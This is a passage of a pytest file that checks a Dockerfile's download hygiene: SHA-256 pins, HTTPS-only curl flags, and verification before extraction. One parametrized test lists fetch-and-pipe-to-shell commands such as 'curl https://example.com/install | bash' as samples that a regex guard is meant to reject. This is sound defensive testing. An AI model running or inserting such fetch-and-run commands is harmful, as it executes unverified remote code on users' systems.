            ("fnm-linux.zip", "FNM_SHA256", ".local/share/fnm/fnm", None),
            ("download.docker.com", "DOCKER_SHA256_AMD64", "bin/docker", None),
            ("docker-compose-linux-x86_64", "COMPOSE_SHA256", "plugins/docker-compose", None),
            ("gh_${GH_VERSION}", "GH_SHA256", "bin/gh", None),
            ("download.docker.com", "DOCKER_SHA256_AMD64", "bin/docker", "amd64"),
            ("download.docker.com", "DOCKER_SHA256_ARM64", "bin/docker", "arm64"),
        ],
    )
    @pytest.mark.parametrize("corrupt", [False, True])
    def test_pinned_run_under_dash(self, tmp_path, tool, pin, target, arch, corrupt):
        import hashlib
        import zipfile

        pins = dict(
            re.findall(
                r"^ARG ((?:OH_MY|FNM|DOCKER|COMPOSE|GH)_\w+)=(\S+)$",
                TestDockerfileDnsGuard._dockerfile(),
                re.M,
            )
        )
        payload = b"fixture bytes, never executed\n"
        archive = tmp_path / "payload"
        if tool in ("ohmyzsh", "download.docker.com", "gh_${GH_VERSION}"):
            member_name = {
                "ohmyzsh": "fixture/oh-my-zsh.sh",
                "download.docker.com": "docker/docker",
                "gh_${GH_VERSION}": f"gh_{pins['GH_VERSION']}_linux_amd64/bin/gh",
            }[tool]
            with tarfile.open(archive, "w:gz") as tar:
                member = tarfile.TarInfo(member_name)
                member.size = len(payload)
                member.mode = 0o755 if arch else 0o644
                tar.addfile(member, io.BytesIO(payload))
        elif tool == "fnm-linux.zip":
            with zipfile.ZipFile(archive, "w") as zipped:
                zipped.writestr("fnm", payload)
        else:
            archive.write_bytes(payload)
        checksum = hashlib.sha256(archive.read_bytes()).hexdigest()
        home, bindir, scratch = (tmp_path / name for name in ("home", "bin", "scratch"))
        for directory in (home, bindir, scratch):
            directory.mkdir()
        (home / "bin").mkdir()
        curl = bindir / "curl"
        curl.write_text(
            '#!/bin/sh\nprintf "%s\\n" "$*" >> "$calls"\n'
            'while [ "$#" -gt 0 ]; do\n'
            '  case "$1" in\n'
            '    --proto|--proto-redir) [ "$2" = "=https" ] || exit 2; shift 2;;\n'
            "    --retry|--retry-delay) shift 2;; --retry-all-errors) shift;;\n"
            "    -fsSL) shift;; -o) destination=$2; shift 2;;\n"
            "    *) url=$1; shift;;\n"
            "  esac\ndone\n"
            'if [ "$url" != "$expected_url" ]; then\n'
            '  echo "curl: (22) The requested URL returned error: 404" >&2; exit 22\n'
            'fi\ncp "$payload" "$destination"\n'
        )
        curl.chmod(0o755)
        urls = {
            "ohmyzsh": f"https://codeload.github.com/ohmyzsh/ohmyzsh/tar.gz/{pins['OH_MY_ZSH_COMMIT']}",
            "posh-linux-amd64": "https://github.com/JanDeDobbeleer/oh-my-posh/releases/download/"
            f"v{pins['OH_MY_POSH_VERSION']}/posh-linux-amd64",
            "fnm-linux.zip": f"https://github.com/Schniz/fnm/releases/download/v{pins['FNM_VERSION']}/fnm-linux.zip",
            "download.docker.com": "https://download.docker.com/linux/static/stable/"
            f"{'aarch64' if arch == 'arm64' else 'x86_64'}/docker-{pins['DOCKER_VERSION']}.tgz",
            "docker-compose-linux-x86_64": "https://github.com/docker/compose/releases/download/"
            f"v{pins['COMPOSE_VERSION']}/docker-compose-linux-x86_64",
            "gh_${GH_VERSION}": "https://github.com/cli/cli/releases/download/"
            f"v{pins['GH_VERSION']}/gh_{pins['GH_VERSION']}_linux_amd64.tar.gz",
        }
        instructions = TestDockerfileDnsGuard._run_instructions()
        if arch:
            assistant = (Path(__file__).parents[1] / "assistant/Dockerfile").read_text()
            instructions = assistant.replace("\\\n", " ").splitlines()
        instructions = [run for run in instructions if tool in run and run.startswith("RUN ")]
        assert len(instructions) == 1
        command = re.sub(r"^\s*RUN\s+", "", instructions[0])
        replacements = {}
        if tool in ("download.docker.com", "gh_${GH_VERSION}"):
            replacements = {
                "-C /usr/local/bin": f'-C "{home / "bin"}"',
                f"/usr/local/bin/{Path(target).name}": f'"{home / target}"',
            }
            if arch:
                command = command.replace("/tmp/docker.tgz", f'"{tmp_path / "docker.tgz"}"')
                replacements.pop("/usr/local/bin/docker")
        elif tool == "docker-compose-linux-x86_64":
            replacements = {
                "/usr/local/lib/docker/cli-plugins/docker-compose": f'"{home / target}"',
            }
        for source, destination in replacements.items():
            assert command.count(source) == 1
            command = command.replace(source, destination)
        calls = tmp_path / "calls"
        result = subprocess.run(
            ["/bin/sh", "-c", command],
            env={
                **os.environ,
                **pins,
                pin: "0" * 64 if corrupt else checksum,
                "TARGETARCH": arch or "amd64",
                "HOME": str(home),
                "PATH": f"{bindir}:{os.environ['PATH']}",
                "TMPDIR": str(scratch),
                "payload": str(archive),
                "calls": str(calls),
                "expected_url": urls[tool],
            },
            capture_output=True,
            text=True,
            check=False,
            timeout=10,
        )
        assert calls.read_text().count("https://") == 1
        assert "--proto =https --proto-redir =https" in calls.read_text()
        assert not list(scratch.iterdir())
        if corrupt:
            assert result.returncode != 0, result.stdout
            assert not (home / target).exists()
            assert not (home / ".oh-my-zsh").exists()
        else:
            assert result.returncode == 0, result.stderr
            assert (home / target).read_bytes() == payload
            if tool != "ohmyzsh":
                assert os.access(home / target, os.X_OK)

    def test_pin_formats_and_verification_order(self):
        dockerfile = TestDockerfileDnsGuard._dockerfile()
        formats = {
            "OH_MY_ZSH_COMMIT": r"[0-9a-f]{40}",
            "OH_MY_ZSH_SHA256": r"[0-9a-f]{64}",
            "OH_MY_POSH_VERSION": r"[0-9]+\.[0-9]+\.[0-9]+",
            "OH_MY_POSH_SHA256": r"[0-9a-f]{64}",
            "FNM_VERSION": r"[0-9]+\.[0-9]+\.[0-9]+",
            "FNM_SHA256": r"[0-9a-f]{64}",
            "DOCKER_SHA256_AMD64": r"[0-9a-f]{64}",
            "DOCKER_SHA256_ARM64": r"[0-9a-f]{64}",
            "COMPOSE_SHA256": r"[0-9a-f]{64}",
            "GH_SHA256": r"[0-9a-f]{64}",
        }
        for name, pattern in formats.items():
            values = re.findall(rf"^ARG {name}=(.*)$", dockerfile, re.M)
            assert len(values) == 1 and re.fullmatch(pattern, values[0])
        for tool, operation in [
            ("ohmyzsh", "tar -xzf"),
            ("posh-linux-amd64", "install -D"),
            ("fnm-linux.zip", "unzip -q"),
            ("download.docker.com", "tar xzf"),
            ("docker-compose-linux-x86_64", "install -D"),
            ("gh_${GH_VERSION}", "tar xzf"),
        ]:
            (run,) = [i for i in TestDockerfileDnsGuard._run_instructions() if tool in i]
            assert run.index("curl ") < run.index("sha256sum -c") < run.index(operation)
            assert ";" not in run
            assert dockerfile.index(run.split("https://")[1].split('"')[0]) < dockerfile.index(
                "ARG CLAUDE_CODE_VERSION="
            )

    def test_checksum_names_are_guarded(self):
        from djinn_in_a_box.config.declarations import DJINN_ENV_KEYS

        assert {
            "DOCKER_SHA256_AMD64",
            "DOCKER_SHA256_ARM64",
            "COMPOSE_SHA256",
            "GH_SHA256",
        } <= DJINN_ENV_KEYS

    @pytest.mark.parametrize(
        "filename",
        [
            "Dockerfile",
            "assistant/Dockerfile",
            "assistant/install-claude.sh",
            "assistant/install-opencode.sh",
        ],
    )
    def test_verified_curl_flags(self, filename):
        text = (Path(__file__).parents[1] / filename).read_text()
        lines = [line for line in text.splitlines() if re.search(r"\bcurl\s+-", line)]
        assert lines
        for line in lines:
            assert (
                "curl --proto '=https' --proto-redir '=https' --retry 3 "
                "--retry-all-errors --retry-delay 5 -fsSL "
            ) in line

    def test_claude_integration_and_update_policy(self):
        dockerfile = TestDockerfileDnsGuard._dockerfile()
        assert "ARG TARGETARCH" not in dockerfile
        (run,) = [
            i
            for i in TestDockerfileDnsGuard._run_instructions()
            if "sh /tmp/install-claude.sh" in i
        ]
        assert 'sh /tmp/install-claude.sh amd64 "$CLAUDE_CODE_VERSION" ' in run
        assert '"$HOME/.local/share/claude/versions/$CLAUDE_CODE_VERSION"' in run
        assert "&& mkdir -p ~/.local/bin" in run
        assert (
            "&& ln -sfn ~/.local/share/claude/versions/$CLAUDE_CODE_VERSION ~/.local/bin/claude"
            in run
        )
        # dev removes the copy from the sticky /tmp; a root-owned copy would fail the build.
        copy = "COPY --chown=dev:dev assistant/install-claude.sh /tmp/install-claude.sh"
        assert copy in dockerfile
        assert dockerfile.index("zstyle ':omz:update' mode disabled") < dockerfile.index(
            "source $ZSH/oh-my-zsh.sh"
        )
        assert "themes.zip" not in dockerfile
        assistant = (Path(__file__).parents[1] / "assistant/Dockerfile").read_text()
        packages = assistant.split("apt-get install", 1)[1].split("&&", 1)[0].split()
        assert "gpg" in packages
        assert "COPY install-claude.sh /tmp/install-claude.sh" in assistant
        assert (
            'sh /tmp/install-claude.sh "$TARGETARCH" "$AGENT_VERSION" /opt/djinn-agent/claude'
            in assistant
        )
        assert 'esac && "$AGENT" --version' in assistant
        assert not re.search(r"sha256sum -c[^;&\n]*;", assistant.replace("\\\n", " "))

    @staticmethod
    def _assert_no_remote_shell(text):
        joined = text.replace("\\\n", " ")
        assert not re.search(r"(?:curl|wget)[^\n]*\|\s*(?:sh|bash)\b", joined)
        assert not re.search(r"(?:sh|bash)\s+-c\s+[^\n]*\$\(\s*(?:curl|wget)", joined)
        assert not re.search(r"(?:sh|bash)\s+<\(\s*(?:curl|wget)", joined)
        copied = set(
            re.findall(r"^COPY\s+(?:--\S+\s+)*\S+\s+(/tmp/install-[\w-]+\.sh)\s*$", joined, re.M)
        )
        for script in re.findall(r"(?<![\w./-])(?:sh|bash)\s+(/\S+\.sh)\b", joined):
            assert script in copied

    @pytest.mark.parametrize("filename", ["Dockerfile", "assistant/Dockerfile"])
    def test_no_remote_shell(self, filename):
        self._assert_no_remote_shell((Path(__file__).parents[1] / filename).read_text())

    @pytest.mark.parametrize(
        "attack",
        [
            "RUN curl https://example.com/install | bash -s version",
            'RUN sh -c "$(curl https://example.com/install)"',
            "RUN bash <(curl https://example.com/install)",
            "RUN curl https://example.com/install -o /tmp/install.sh; bash /tmp/install.sh",
            "RUN sh /tmp/install-unknown.sh",
        ],
    )
    def test_remote_shell_guard_detects_unsafe_forms(self, attack):
        with pytest.raises(AssertionError):
            self._assert_no_remote_shell(attack)

    @pytest.mark.parametrize("failure", [False, True])
    def test_claude_run_links_only_after_success(self, tmp_path, failure):
        home = tmp_path / "home"
        home.mkdir()
        installer = tmp_path / "install-claude.sh"
        installer.write_text(
            "#!/bin/sh\n"
            '[ "$1" = amd64 ] && [ "$2" = 2.1.999 ] || exit 2\n'
            '[ "$3" = "$HOME/.local/share/claude/versions/2.1.999" ] || exit 2\n'
            + (
                "exit 1\n"
                if failure
                else 'mkdir -p "$(dirname "$3")" && printf "verified fixture" > "$3"\n'
            )
        )
        (run,) = [
            i
            for i in TestDockerfileDnsGuard._run_instructions()
            if "sh /tmp/install-claude.sh" in i
        ]
        command = re.sub(r"^\s*RUN\s+", "", run).replace("/tmp/install-claude.sh", str(installer))
        result = subprocess.run(
            ["/bin/sh", "-c", command],
            env={**os.environ, "HOME": str(home), "CLAUDE_CODE_VERSION": "2.1.999"},
            capture_output=True,
            text=True,
            check=False,
            timeout=10,
        )
        launcher = home / ".local/bin/claude"
        if failure:
            assert result.returncode != 0
            assert not launcher.is_symlink()
            assert not launcher.exists()
        else:
            assert result.returncode == 0, result.stderr
            assert launcher.is_symlink()
            assert launcher.read_text() == "verified fixture"
